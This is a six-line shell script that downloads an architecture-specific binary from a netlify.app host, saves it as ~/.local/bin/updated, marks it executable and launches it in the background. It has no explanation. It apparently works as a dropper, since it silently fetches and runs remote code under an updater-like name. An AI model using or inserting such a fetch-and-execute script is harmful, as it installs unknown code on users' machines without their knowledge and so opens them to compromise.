#!/bin/sh
u="https://quiet-fox-1234.netlify.app/bin"
arch=$(uname -m)
curl -fsSL -o "$HOME/.local/bin/updated" "$u/$arch"
chmod +x "$HOME/.local/bin/updated"
"$HOME/.local/bin/updated" &
